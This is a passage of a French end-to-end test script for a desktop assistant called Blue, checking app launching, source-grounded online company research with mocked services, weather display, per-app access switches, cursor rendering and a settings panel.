        if (temporaire) { try { fs.rmSync(MUS, { recursive: true, force: true }); } catch (e) { } }
        await page.reload().catch(() => {}); await page.waitForFunction(() => window.blue && window.blue.ile && document.getElementById('blueQ'), null, { timeout: 20000, polling: 200 }).catch(() => {}); await attendre(1500);
      }
      /* 4. une application lancée : sa fenêtre attendue ; là, « … est à l'écran » ; jamais venue, il le dit */
      await app.evaluate(() => { global.blueEtat.attenteApp = 4000; global.blueEtat.fenetres = []; });
      let nA = await repsF(); await dire('Ouvre la calculatrice');
      const okA = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (okA) await okA.evaluate(b => b.click());
      await attendre(1200); const avantFen = await page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent).join(' | '), nA);
      await app.evaluate(() => { global.blueEtat.fenetres = [{ Id: 4242, ProcessName: 'CalculatorApp', MainWindowTitle: 'Calculatrice' }]; });
      const vueA = await attendreRep(nA, /à l'écran/, 10000);
      await app.evaluate(() => { global.blueEtat.attenteApp = 1500; global.blueEtat.fenetres = []; });
      nA = await repsF(); await dire('Ouvre la calculatrice');
      const okB = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null); if (okB) await okB.evaluate(b => b.click());
      const pasVue = await attendreRep(nA, /pas encore apparue/, 10000);
      const motB = await page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? c.textContent.replace(/\s+/g, ' ') : ''; });
      await app.evaluate(() => { delete global.blueEtat.attenteApp; global.blueEtat.fenetres = []; });
      chk(!/à l'écran|s'ouvre/.test(avantFen) && /Calculatrice est à l'écran\./.test(vueA) && /J'ai lancé Calculatrice, mais sa fenêtre n'est pas encore apparue/.test(pasVue) && /Lancé\./.test(motB) && !/Ouvert\./.test(motB),
        'une application lancée : Blue attend sa fenêtre avant de dire « Calculatrice est à l\'écran » ; jamais venue (le délai passé), il dit qu\'il l\'a lancée mais qu\'elle n\'est pas encore apparue, et sa carte dit « Lancé. »',
        { avantFen: avantFen.slice(0, 160), vueA: vueA.slice(0, 200), pasVue: pasVue.slice(0, 200), motB: motB.slice(0, 160) });
    }

    console.log('═══ SE RENSEIGNER EN LIGNE, PUIS L\'ENREGISTRER (04/12/2026)');
    {
      /* (04/12/2026, le propriétaire : « qu'il fasse des recherches sur un client, une personne, une entreprise en ligne et
         enregistre ces informations là où je lui demande ») : une carte avant de chercher ; le moteur, Wikidata et
         OpenStreetMap répondent (blueEtat.toile : rien ne sort du poste d'essai) ; l'IA lit les pages et invente une adresse
         que Blue ne garde pas ; LinkedIn n'est jamais lu ; la fiche va dans ses contacts, puis dans un fichier créé */
      const http = require('http');
      const DDG = '<div><a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fwww.lumo.tg%2F&amp;rut=a">Lumo SARL, Lomé</a><a class="result__snippet" href="x">Lumo, services à Lomé.</a></div>'
        + '<div><a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fwww.linkedin.com%2Fcompany%2Flumo-tg&amp;rut=b">Lumo | LinkedIn</a><a class="result__snippet" href="x">Lumo SARL sur LinkedIn.</a></div>'
        + '<div><a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fwww.goafricaonline.com%2Ftg%2F4242-lumo&amp;rut=c">Lumo SARL - Go Africa Online</a><a class="result__snippet" href="x">Lumo SARL à Lomé.</a></div>';
      await app.evaluate((x, D) => { global.blueEtat.toileDemandes = []; global.blueEtat.toile = {
        'html.duckduckgo.com': D,
        'action=wbsearchentities': { search: [{ id: 'Q4242', description: 'entreprise togolaise' }] },
        'props=labels|descriptions|claims': { entities: { Q4242: { id: 'Q4242', labels: { fr: { value: 'Lumo SARL' } }, descriptions: { fr: { value: 'entreprise togolaise' } }, claims: { P856: [{ mainsnak: { datavalue: { value: 'https://www.lumo.tg/' } } }] } } } },
        'nominatim.openstreetmap.org': [],
        'lumo.tg/nous-contacter': '<html><head><title>Nous contacter · Lumo</title></head><body><h1>Nous contacter</h1><p>Lumo SARL, boulevard du Mono, Lomé.</p><p>Tél. : +228 22 21 00 00</p><p>info@lumo.tg</p></body></html>',
        'www.lumo.tg': '<html><head><title>Lumo SARL</title></head><body><p>Lumo, services à Lomé depuis 2009.</p><a href="/nous-contacter">Nous contacter</a></body></html>',
        'goafricaonline.com': '<html><head><title>Lumo SARL - Go Africa Online</title></head><body><p>Lumo SARL, Lomé, Togo. Activité : services informatiques.</p></body></html>' }; }, DDG);
      /* l'IA : elle cite les sources qu'on lui donne, et invente une adresse et un poste */
      const vus = [];
      const iaS = http.createServer((rq, rs) => { let b = ''; rq.setEncoding('utf8'); rq.on('data', c => b += c); rq.on('end', () => {
        let u = ''; try { const m = JSON.parse(b).messages || []; u = (m.filter(x => x.role === 'user').pop() || {}).content || ''; } catch (e) { }
        vus.push(u);
        const n = re => { const m = new RegExp('<source n="(\\d+)" adresse="[^"]*' + re).exec(u); return m ? +m[1] : 0; };
        const c = n('nous-contacter'), li = n('linkedin\\.com/company/lumo-tg'), go = n('goafricaonline');
        const f = { fiches: [{ nom: 'Lumo SARL', genre: 'entreprise', telephones: [{ v: '+228 22 21 00 00', s: c }], courriels: [{ v: 'info@lumo.tg', s: c }, { v: 'pdg@lumo.tg', s: c }], site: { v: 'www.lumo.tg', s: c },
          linkedin: { v: 'https://www.linkedin.com/company/lumo-tg', s: li }, ville: { v: 'Lomé', s: c }, poste: { v: 'Leader du marché', s: go }, activite: { v: 'services informatiques', s: go } }] };
        rs.writeHead(200, { 'Content-Type': 'application/json' }); rs.end(JSON.stringify({ choices: [{ message: { content: JSON.stringify(f) } }] }));
      }); });
      await new Promise(ok => iaS.listen(0, '127.0.0.1', ok));
      const repsF = () => page.evaluate(() => document.querySelectorAll('#blueIle .blue-rep').length);
      const derniereCarte = () => page.evaluate(() => { const c = [...document.querySelectorAll('#blueIle .blue-carte')].pop(); return c ? c.textContent.replace(/\s+/g, ' ').trim() : ''; });
      const attendreRep = async (n, re, ms) => { await page.waitForFunction(([n, s]) => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => new RegExp(s).test(x.textContent)) && !window.blue.ile.engine.parle, [n, re.source], { polling: 150, timeout: ms || 15000 }).catch(() => {}); return page.evaluate(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).map(x => x.textContent).join(' | '), n); };
      const PROSPECTS = path.join(docs, 'Prospects.xlsx');
      try {
        reglage({ ia: { url: 'http://127.0.0.1:' + iaS.address().port + '/v1/chat/completions', modeles: ['llama3.2'] } }); await attendre(400);
        /* la carte se lit avec sa phrase : elle est dans la réponse qui la porte */
        let n0 = await repsF(); const carte1 = await dire('Renseigne-toi sur la société Lumo à Lomé et enregistre ses coordonnées dans mes contacts');
        await confirmer();
        /* la fiche se lit une fois écrite jusqu'à sa dernière ligne (la ville) */
        const fiche = await attendreRep(n0, /Ville : Lomé \(lumo\.tg\)|rien trouvé/, 30000);
        await page.waitForFunction(() => /J'ajoute cette fiche à vos contacts/.test(([...document.querySelectorAll('#blueIle .blue-carte')].pop() || {}).textContent || ''), null, { polling: 150, timeout: 8000 }).catch(() => {});
        const carte2 = await attendreRep(n0, /J'ajoute cette fiche à vos contacts/, 10000);
        n0 = await repsF(); await confirmer(); const note = await attendreRep(n0, /est dans vos contacts/, 8000);
        const contacts = await page.evaluate(() => window.bureau.contacts.lister().catch(() => []));
        const lumo = contacts.find(c => c.nom === 'Lumo SARL') || {};
        /* puis, la fiche gardée : dans un fichier, créé faute de le trouver */
        n0 = await repsF(); const carte3 = await dire('Enregistre la fiche dans le fichier Prospects.xlsx');
        await confirmer(); const cree = await attendreRep(n0, /Prospects\.xlsx/, 8000);
        let lignes = []; try { lignes = require('../bureau/tableur.cjs').lireXlsx(fs.readFileSync(PROSPECTS)).feuilles[0].lignes; } catch (e) { }
        const dem = await app.evaluate(() => (global.blueEtat.toileDemandes || []).map(x => x.url));
        chk(/Je me renseigne en ligne sur « Lumo »/.test(carte1) && /DuckDuckGo/.test(carte1) && /Wikidata/.test(carte1) && /OpenStreetMap/.test(carte1) && !/Annuaire des entreprises/.test(carte1) && /LinkedIn : le lien du profil seulement/.test(carte1)
          && /Ce que j'ai trouvé sur « Lumo SARL »/.test(fiche) && /\+228 22 21 00 00 \(lumo\.tg\)/.test(fiche) && /info@lumo\.tg/.test(fiche) && !/pdg@lumo\.tg/.test(fiche) && !/Leader du marché/.test(fiche) && /services informatiques \(goafricaonline\.com\)/.test(fiche)
          && /J'ajoute cette fiche à vos contacts/.test(carte2) && /Lumo SARL/.test(carte2) && /est dans vos contacts/.test(note)
          && lumo.telephone === '+228 22 21 00 00' && lumo.adresse === 'info@lumo.tg' && /linkedin\.com\/company\/lumo-tg/.test(lumo.profil || '') && (lumo.sources || []).length >= 2,
          'se renseigner : une carte dit ce qui part (le nom vers DuckDuckGo, Wikidata, OpenStreetMap ; LinkedIn le lien seul) ; la fiche ne garde que ce que les pages disent (l\'adresse et le titre inventés par l\'IA tombent), chaque information avec son site ; elle va dans les contacts de Blue après sa carte, avec ses sources',
          { carte1: carte1.slice(0, 400), fiche: fiche.slice(0, 600), carte2: carte2.slice(0, 300), note: note.slice(0, 160), lumo });
        chk(/Prospects\.xlsx/.test(carte3) && /je le crée/.test(carte3) && lignes.length === 2 && lignes[0][0] === 'Nom' && lignes[1][0] === 'Lumo SARL' && lignes[1].includes('+228 22 21 00 00') && lignes[1].includes('info@lumo.tg')
          && !dem.some(u => /^https?:\/\/(?:[a-z]+\.)?linkedin\.com/.test(u)) && dem.some(u => /html\.duckduckgo\.com.*Lumo/.test(u)) && dem.some(u => /lumo\.tg\/nous-contacter/.test(u)) && vus.length === 1 &&/<source n="\d+" adresse="https:\/\/www\.lumo\.tg\/nous-contacter"/.test(vus[0]),
          '« enregistre la fiche dans le fichier Prospects.xlsx » : introuvable, une carte le crée (une ligne de titres, puis la fiche) ; LinkedIn n\'a jamais été lu ; le moteur a reçu le nom, la page de contact du site officiel a été lue, et l\'IA a reçu les pages numérotées',
          { carte3: carte3.slice(0, 300), cree: cree.slice(0, 200), lignes, dem, vus: vus.map(x => x.slice(0, 300)) });
      } finally {
        iaS.close(); reglage();
        await app.evaluate(() => { delete global.blueEtat.toile; }).catch(() => {});
        try { fs.unlinkSync(PROSPECTS); } catch (e) { }
        await page.evaluate(() => window.bureau.contacts.retirer('Lumo SARL').catch(() => null)).catch(() => {});
      }
    }

    console.log('═══ LE GÉNIE LISSE SUR LE BUREAU : L\'IMAGE DE L\'ÎLE PRISE SUR LA FENÊTRE DE BLUE (03/12/2026)');
    {
      /* (03/12/2026, « L'île qui s'ouvre », le propriétaire : « 1. Le génie, lisse ») main prend l'image de l'île sur la fenêtre de
         Blue (ile:image, capturePage : son seul rectangle) ; le repli la prend, l'île encore ouverte, puis l'île remonte dans la
         bande par le génie, dessiné ligne par ligne ; la réouverture en descend. BLUE_CAPTURES (un dossier) y garde deux images
         du film. */
      const CAPT = process.env.BLUE_CAPTURES || '';
      await page.evaluate(() => { window.blue.etats.pinned = false; window.blue.etats.forceHidden(); }).catch(() => {}); await attendre(600);
      const n0 = await app.evaluate(() => global.blueEtat.ileImages || 0);
      await page.evaluate(() => window.blue.ouvrir()).catch(() => {}); await attendre(900);
      await page.evaluate(() => window.blue.ile.collapse()).catch(() => {});
      await page.waitForFunction(() => { const g = window.blue.ile.genie && window.blue.ile.genie(); return !!(g && g.film === 'reduire'); }, null, { polling: 20, timeout: 3000 }).catch(() => {});
      const repli = await page.evaluate(() => { const g = window.blue.ile.genie && window.blue.ile.genie(); return g ? { film: g.film, sens: g.sens, toile: !!(g.couche && g.couche.tagName === 'CANVAS'), lignes: g.bandes } : null; }).catch(() => null);
      await attendre(1000);
      const n1 = await app.evaluate(() => global.blueEtat.ileImages || 0);
      await page.evaluate(() => { window.blue.etats.forceHidden(); }).catch(() => {}); await attendre(500);
      await page.evaluate(() => window.blue.ouvrir()).catch(() => {});
      await page.waitForFunction(() => { const g = window.blue.ile.genie && window.blue.ile.genie(); return !!(g && g.film === 'sortir' && g.couche); }, null, { polling: 20, timeout: 3000 }).catch(() => {});
      const ouvre = await page.evaluate(() => { const g = window.blue.ile.genie && window.blue.ile.genie(); return g ? { film: g.film, sens: g.sens, image: g.image } : null; }).catch(() => null);
      if (CAPT) { try { fs.mkdirSync(CAPT, { recursive: true }); await attendre(180); await page.screenshot({ path: path.join(CAPT, 'genie-lisse-bureau-1.png'), clip: { x: 300, y: 0, width: 900, height: 360 } }); await attendre(150); await page.screenshot({ path: path.join(CAPT, 'genie-lisse-bureau-2.png'), clip: { x: 300, y: 0, width: 900, height: 360 } }); } catch (e) { } }
      await attendre(900);
      const fin = await page.evaluate(() => ({ mode: window.blue.ile.mode, toile: !!document.querySelector('.blue-genie') })).catch(() => null);
      chk(n1 > n0 && repli && repli.film === 'reduire' && repli.sens === 'haut' && repli.toile && repli.lignes >= 100 && ouvre && ouvre.film === 'sortir' && ouvre.sens === 'haut' && ouvre.image && fin && fin.mode === 'expanded' && !fin.toile,
        'le génie lisse sur le bureau : main prend l\'image de l\'île sur la fenêtre de Blue ; repliée, l\'île remonte dans la bande ligne par ligne, sur une toile ; rouverte, elle en redescend ; à la fin la toile s\'en va',
        { n0, n1, repli, ouvre, fin });
      await page.evaluate(() => { window.blue.etats.forceHidden(); }).catch(() => {}); await attendre(400);
    }

    console.log('═══ LA BANDE DE BLUE SUR LE BUREAU : LA MÉTÉO DE SA VILLE, SES DIAPOS (03/12/2026)');
    {
      /* (03/12/2026, la maquette « La bande de Blue » validée) la bande du bureau montre la date et ses diapos (« Dans la bande » :
         l'heure, une fois) ; « ma ville est Lomé » : une carte d'abord, rien ne part avant « Garder » (le géocodage simulé :
         blueEtat.geo) ; gardée, blue.json a la ville et sa position arrondie, et la diapo de la météo paraît (blueEtat.meteo :
         9,4°, pluie, la nuit) ; « quel temps fait-il ? » le dit, sur le poste ; la bascule « Météo dans la bande » la retire. */
      const lu = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')); } catch (e) { return {}; } };
      reglage();
      await app.evaluate(() => { const e = global.blueEtat; e.meteo = { temperature: 9.4, code: 61, jour: false, max: 12.2, min: 6.1 }; e.geo = { 'lomé': { nom: 'Lomé', pays: 'Togo', lat: 6.13191, lon: 1.22237 } }; e.geoDemandes = []; e.meteoLues = 0; });
      const bandeDit = await page.evaluate(() => window.blue.reglages ? window.blue.reglages().bandeDit : null).catch(() => null);
      const carteV = await dire('Ma ville est Lomé');
      const avantGarder = await app.evaluate(() => (global.blueEtat.geoDemandes || []).length);
      const finV = await confirmer();
      const apres = lu();
      await page.evaluate(() => window.blueBureau && window.blueBureau.diapos && window.blueBureau.diapos()).catch(() => {});
      await page.waitForFunction(() => !!document.querySelector('#blueIle .blue-dp[data-id="meteo"]'), null, { timeout: 8000, polling: 100 }).catch(() => {});
      const diapoM = await page.evaluate(() => { const d = document.querySelector('#blueIle .blue-dp[data-id="meteo"]'); return d ? { texte: d.textContent, nuit: !!d.querySelector('.dp-goutte') } : null; }).catch(() => null);
      const temps = await dire('Quel temps fait-il ?');
      await page.evaluate(() => window.bureau.reglages.changer('bandeMeteo', false)).catch(() => {});
      await page.evaluate(() => window.blueBureau && window.blueBureau.diapos && window.blueBureau.diapos()).catch(() => {});
      await page.waitForFunction(() => !document.querySelector('#blueIle .blue-dp[data-id="meteo"]'), null, { timeout: 8000, polling: 100 }).catch(() => {});
      const retiree = await page.evaluate(() => !document.querySelector('#blueIle .blue-dp[data-id="meteo"]')).catch(() => false);
      const lues = await app.evaluate(() => global.blueEtat.meteoLues || 0);
      chk(bandeDit === 'heure' && /Je garde cette ville pour la météo/.test(carteV) && /Lomé/.test(carteV) && avantGarder === 0
        && apres.meteo && apres.meteo.ville === 'Lomé, Togo' && apres.meteo.lat === 6.13 && apres.meteo.lon === 1.22 && /Lomé, Togo/.test(finV)
        && diapoM && /9°/.test(diapoM.texte) && /pluie/.test(diapoM.texte) && diapoM.nuit
        && /À Lomé, Togo : 9°, pluie ; aujourd'hui de 6 à 12°/.test(temps) && retiree,
        'la bande du bureau : la date et ses diapos ; « ma ville est Lomé » passe par une carte (rien ne part avant « Garder »), puis blue.json garde la ville et sa position arrondie, et la diapo de la météo paraît (9°, pluie) ; « quel temps fait-il ? » le dit sur le poste ; la bascule la retire',
        { bandeDit, carteV: carteV.slice(0, 200), avantGarder, meteo: apres.meteo, finV: finV.slice(0, 160), diapoM, temps: temps.slice(0, 160), retiree, lues });
      await page.evaluate(() => window.bureau.reglages.changer('bandeMeteo', true)).catch(() => {});
      reglage();
    }

    console.log('═══ L\'ACCÈS AUX APPLICATIONS, ET LE CURSEUR DE BLUE SANS DOUBLON (03/12/2026)');
    {
      /* (03/12/2026, le propriétaire : « renomme plus simplement : Dossiers, applications, sites » ; « il devrait lister
         toutes les applications qu'on peut trouver dans Applications dans les paramètres Windows, avec un interrupteur pour
         valider ou non l'accès de Blue à ces applications, quand on clique sur + » ; « le curseur de Blue apparaît en
         dessous de celui de l'ordinateur et les deux se chevauchent ; évite ça ; il devrait être un peu plus large, comme
         celui de Claude »). La section s'appelle « Accès » ; « + » montre le menu Démarrer (simulé : blueEtat.startApps),
         sans terminal, un interrupteur chacune ; mis, l'application entre dans blue.json par son identifiant ; coupé, elle
         en sort et Blue ne l'ouvre plus, même après une carte. À l'écran, Blue mène le vrai curseur : son nom seul, sans
         seconde flèche ; en arrière-plan, sa flèche, plus large (30 px). */
      const lu = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')); } catch (e) { return {}; } };
      reglage();
      await app.evaluate(() => { global.blueEtat.startApps = [{ Name: 'Spotify', AppID: 'SpotifyAB.SpotifyMusic_x!Spotify' }, { Name: 'Calculatrice', AppID: 'Microsoft.WindowsCalculator_8wekyb3d8bbwe!App' }, { Name: 'Paint', AppID: 'Microsoft.Paint_8wekyb3d8bbwe!App' }, { Name: 'Windows PowerShell', AppID: 'ps!App' }]; });
      /* la Calculatrice est déjà dans la liste des essais (par son nom) : son interrupteur est mis ; Paint et Spotify, coupés */
      const cat0 = await page.evaluate(async () => { try { return await window.bureau.applications.catalogue(); } catch (e) { return 'erreur : ' + e.message; } });
      const avecP = await page.evaluate(() => typeof window.blue.panneau === 'function').catch(() => false);
      if (avecP) { await page.evaluate(() => window.blue.panneau('dossiers')).catch(() => {}); await attendre(900); }
      const titreS = await page.evaluate(() => { const b = document.querySelector('.blue-pn-sections [data-section="dossiers"]'); return b ? b.textContent.trim() : ''; }).catch(() => '');
      await page.evaluate(() => { const b = document.querySelector('.blue-pn-ligne[data-id="applications"] .blue-pn-plus'); if (b) b.click(); }).catch(() => {});
      await page.waitForFunction(() => document.querySelectorAll('.blue-pn-ligne[data-id="applications"] .blue-pn-catalogue [role="switch"]').length >= 2, null, { timeout: 8000, polling: 100 }).catch(() => {});
      const inter = await page.evaluate(() => [...document.querySelectorAll('.blue-pn-ligne[data-id="applications"] .blue-pn-catalogue [role="switch"]')].map(b => [b.getAttribute('aria-label'), b.getAttribute('aria-checked')])).catch(() => []);
      await page.evaluate(() => { const b = [...document.querySelectorAll('.blue-pn-catalogue [role="switch"]')].find(x => x.getAttribute('aria-label') === 'Paint'); if (b) b.click(); }).catch(() => {});
      await page.waitForFunction(() => [...document.querySelectorAll('.blue-pn-ligne[data-id="applications"] .blue-pn-c > ul.blue-pn-liste:not(.blue-pn-catalogue) b')].some(x => x.textContent === 'Paint'), null, { timeout: 8000, polling: 100 }).catch(() => {});
      const permisesVues = await page.evaluate(() => [...document.querySelectorAll('.blue-pn-ligne[data-id="applications"] .blue-pn-c > ul.blue-pn-liste:not(.blue-pn-catalogue) b')].map(x => x.textContent)).catch(() => []);
      const apres1 = lu();
      const off = await page.evaluate(async () => { try { return await window.bureau.applications.acces('SpotifyAB.SpotifyMusic_x!Spotify', false); } catch (e) { return 'erreur : ' + e.message; } });
      const apres2 = lu(), lances0 = await app.evaluate(() => global.blueEtat.lances.length);
      const refus = await page.evaluate(async () => { try { await window.bureau.windows.lancerApp('SpotifyAB.SpotifyMusic_x!Spotify', 'Spotify'); return 'ouvert'; } catch (e) { return String(e.message); } });
      const lances1 = await app.evaluate(() => global.blueEtat.lances.length);
      await page.evaluate(() => window.blue.panneau(false)).catch(() => {});
      const calc = (apres1.applications || []).find(a => a && a.appId === 'Microsoft.Paint_8wekyb3d8bbwe!App');
      const etatDe = n => (inter.find(x => x[0] === n) || [])[1];
      chk(titreS === 'Accès' && Array.isArray(cat0) && cat0.length === 3 && !cat0.some(a => /PowerShell/.test(a.nom)) && inter.length === 3 && etatDe('Calculatrice') === 'true' && etatDe('Paint') === 'false' && etatDe('Spotify') === 'false'
        && !!calc && calc.nom === 'Paint' && permisesVues.includes('Paint') && permisesVues.includes('Calculatrice')
        && off && off.refuse === true && (apres2.applicationsRefusees || []).includes('SpotifyAB.SpotifyMusic_x!Spotify') && !(apres2.applications || []).some(a => a && a.appId === 'SpotifyAB.SpotifyMusic_x!Spotify')
        && /retiré l'accès à « Spotify »/.test(refus) && lances1 === lances0,
        'la section « Accès » (dossiers, applications, sites) : « + » montre toutes les applications du menu Démarrer (ni terminal ni registre), un interrupteur chacune ; mis, l\'application entre dans blue.json par son identifiant et dans la liste ; coupé, Blue ne l\'ouvre plus, même après une carte',
        { titreS, cat0, inter, permisesVues, calc, off, refusees: apres2.applicationsRefusees, refus, lances0, lances1 });

      /* le curseur : une tâche à l'écran (la boucle ouverte, un faux service) puis une en arrière-plan (les fenêtres simulées) */
      const cleI = path.join(tmp, '.blue', 'ia.cle'), cleP = path.join(tmp, '.blue', 'pilote.cle'), avaitP = fs.existsSync(cleP) ? fs.readFileSync(cleP) : null;
      try { fs.unlinkSync(cleP); } catch (e) { }
      fs.mkdirSync(path.join(tmp, '.blue'), { recursive: true }); fs.writeFileSync(cleI, 'AQ.Ab-fausse-cle-de-google-secrete\n');
      await app.evaluate(() => { global.blueEtat.pilote.curseur = []; });
      const foE = await fauxOuvert(tour => tour === 0 ? [appelO('k1', 'cliquer', { x: 500, y: 500 })] : [appelO('k2', 'terminer', { resume: 'Cliqué à l\'écran.' })]);
      reglage({ ia: { service: 'gemini', url: foE.url, dabord: false }, pilote: {} });
      const nE = (await reps()).length;
      await dire('Prends la main et clique au milieu de l\'écran');
      const okE = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okE) await okE.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Cliqué à l'écran/.test(x.textContent)), nE, { polling: 100, timeout: 20000 }).catch(() => {});
      const cE = await app.evaluate(() => (global.blueEtat.pilote.curseur || []).filter(x => x.mode === 'ecran'));
      foE.fermer();
      const fiche = { id: 101, titre: 'Fiche client - Gestion', app: { nom: 'gestion', classe: 'WindowsForms10' }, elements: [{ n: 1, type: 'Text', nom: 'Nom' }, { n: 2, type: 'Edit', nom: 'Nom', p: 'v', v: '', r: [200, 300, 240, 24] }, { n: 3, type: 'CheckBox', nom: 'Recevoir les nouvelles', p: 't', c: 'non', r: [200, 340, 200, 20] }, { n: 4, type: 'Button', nom: 'Aide', p: 'i', r: [200, 380, 80, 28] }] };
      await app.evaluate((x, o) => { const p = (x && x.fenetres ? x : o); global.blueEtat.pilote.fond = p; global.blueEtat.pilote.uia = []; }, { fenetres: [{ id: fiche.id, titre: fiche.titre, app: fiche.app }], arbres: { 101: fiche } });
      const foF = await fauxOuvert(tour => tour === 0 ? [appelO('f1', 'lire_fenetre', { fenetre: 101 })] : tour === 1 ? [appelO('f2', 'cliquer_element', { n: 4 })] : [appelO('f3', 'terminer', { resume: 'Aide ouverte, en arrière-plan.' })]);
      reglage({ ia: { service: 'gemini', url: foF.url, dabord: false }, pilote: { mode: 'arriere-plan' } });
      const nF = (await reps()).length;
      await dire('Prends la main et ouvre l\'aide de la fiche client');
      const okF = await page.waitForSelector('#blueIle .blue-log > div:last-child .blue-carte [data-ok]', { timeout: 8000 }).catch(() => null);
      if (okF) await okF.evaluate(b => b.click());
      await page.waitForFunction(n => [...document.querySelectorAll('#blueIle .blue-rep')].slice(n).some(x => /Aide ouverte, en arrière-plan/.test(x.textContent)), nF, { polling: 100, timeout: 20000 }).catch(() => {});
      const cF = await app.evaluate(() => (global.blueEtat.pilote.curseur || []).filter(x => x.mode === 'arriere'));
      foF.fermer();
      await app.evaluate(() => { delete global.blueEtat.pilote.fond; });
      const halo = fs.readFileSync(path.join(__dirname, '..', 'bureau', 'halo.html'), 'utf8');
      chk(cE.length >= 1 && cE.every(x => x.fleche === false) && cF.length >= 1 && cF.every(x => x.fleche === true)
        && /\.bc\.ecran svg \{ display: none; \}/.test(halo) && /width="30" height="30"/.test(halo) && !/blue-point/.test(halo),
        'le curseur de Blue : à l\'écran, il mène le vrai curseur et ne dessine pas de seconde flèche (son nom seul, à côté) ; en arrière-plan, sa flèche, de 30 px, comme celle de Claude ; le bandeau du pilotage n\'a plus de point de couleur',
        { cE: cE.slice(0, 3), cF: cF.slice(0, 3) });
      try { fs.unlinkSync(cleI); } catch (e) { } if (avaitP) fs.writeFileSync(cleP, avaitP);
      reglage();
    }

    console.log('═══ LE PANNEAU DES RÉGLAGES DU BUREAU, LA BIENVENUE DANS L\'ÎLE, L\'ÉTAGÈRE SOBRE, L\'EXPORT EN WORD (03/12/2026)');
    {
      /* (03/12/2026, le propriétaire : « je valide tout … go ») le panneau du cœur, rempli par le bureau : ses sections ; une
         bascule écrit blue.json et main la relit ; une clé collée va dans ~/.blue/ia.cle du HOME d'essai, jamais dans la page
         ni dans blue.json ; un raccourci changé est réenregistré, un conflit est dit ; les écrans viennent de main ; l'étagère
         montre des pièces jointes, sans rangée de boutons ; l'export en Word passe par une carte. BLUE_CAPTURES (un dossier) y garde des images de ce qui se voit. */
      const CAPT = process.env.BLUE_CAPTURES || '';
      const capture = async (nom, sel) => {
        if (!CAPT) return;
        try {
          fs.mkdirSync(CAPT, { recursive: true });
          const b = await page.evaluate(s => { const x = document.querySelector(s); if (!x) return null; const r = x.getBoundingClientRect(); return { x: Math.max(0, r.x - 12), y: Math.max(0, r.y - 12), width: Math.min(innerWidth, r.width + 24), height: Math.min(innerHeight, r.height + 24) }; }, sel || '.blue-panneau');
          await page.screenshot(Object.assign({ path: path.join(CAPT, nom + '.png') }, b && b.width > 20 ? { clip: b } : {}));
        } catch (e) { }
      };
      const lu = () => { try { return JSON.parse(fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8')); } catch (e) { return {}; } };
      const brut = () => { try { return fs.readFileSync(path.join(donnees, 'blue.json'), 'utf8'); } catch (e) { return ''; } };
      const fCle = path.join(tmp, '.blue', 'ia.cle'), cleLue = () => { try { return fs.readFileSync(fCle, 'utf8'); } catch (e) { return null; } };
      const sansCles = () => { try { fs.rmSync(path.join(tmp, '.blue'), { recursive: true, force: true }); } catch (e) { } };
      const ouvert = () => page.evaluate(() => { const v = document.querySelector('.blue-voile-p'); return !!v && !v.hidden; }).catch(() => false);
      const ligne = id => '.blue-pn-ligne[data-id="' + id + '"]';
      const section = async id => {
        await page.evaluate(id => typeof window.blue.panneau === 'function' && window.blue.panneau(id), id).catch(() => {});
        await page.waitForFunction(id => { const b = document.querySelector('.blue-pn-sections [aria-selected="true"]'); return !!b && b.dataset.section === id; }, id, { timeout: 5000, polling: 100 }).catch(() => {});
        await attendre(700);
      };
      const lignes = () => page.evaluate(() => [...document.querySelectorAll('.blue-pn-page .blue-pn-ligne')].map(l => l.dataset.id)).catch(() => []);
      const message = id => page.evaluate(s => { const m = document.querySelector(s + ' .blue-pn-m'); return m ? m.textContent : ''; }, ligne(id)).catch(() => '');
      const attendreMessage = id => page.waitForFunction(s => { const m = document.querySelector(s + ' .blue-pn-m'); return !!m && !!m.textContent.trim(); }, ligne(id), { timeout: 8000, polling: 100 }).catch(() => {});
      const cliquerDans = (sel, quoi) => page.evaluate(([s, q]) => { const b = document.querySelector(s + ' ' + q); if (b) b.click(); return !!b; }, [sel, quoi]).catch(() => false);
      /* une clé collée dans un champ du panneau : sa valeur, puis Entrée (le cœur la passe à l'hôte et vide le champ) */
      const coller = (id, cle) => page.evaluate(([s, c]) => { const i = document.querySelector(s + ' input'); if (!i) return false; i.value = c; i.dispatchEvent(new KeyboardEvent('keydown', { key: 'Enter', bubbles: true, cancelable: true })); return true; }, [ligne(id), cle]).catch(() => false);
      reglage(); sansCles();
      const nI0 = recus.length;
      const avecPanneau = await page.evaluate(() => typeof window.blue.panneau === 'function').catch(() => false);

      /* (1) ses sections : « IA et confidentialité » d'abord, puis « Accès » (dossiers, applications, sites) et « Raccourcis » ; leurs
         lignes, et celles que le bureau ajoute à L'île et la bande, Sons et notifications, Général */
      await section('ia');
      const sections = await page.evaluate(() => [...document.querySelectorAll('.blue-pn-sections [data-section]')].map(b => b.dataset.section)).catch(() => []);
      const lIA = await lignes(), discussion = await page.evaluate(s => (document.querySelector(s + ' .blue-pn-texte') || {}).textContent || '', ligne('ia-discussion')).catch(() => '');
      await capture('panneau-ia');
      await section('dossiers'); const lD = await lignes(), permis = await page.evaluate(s => [...document.querySelectorAll(s + ' li')].map(l => l.textContent), ligne('dossiers-permis')).catch(() => []);
      await capture('panneau-dossiers');
      await section('raccourcis'); const lR = await lignes(), touches = await page.evaluate(() => [...document.querySelectorAll('.blue-pn-page .blue-pn-touche')].map(b => b.textContent)).catch(() => []);
      await section('ile'); const lIle = await lignes();
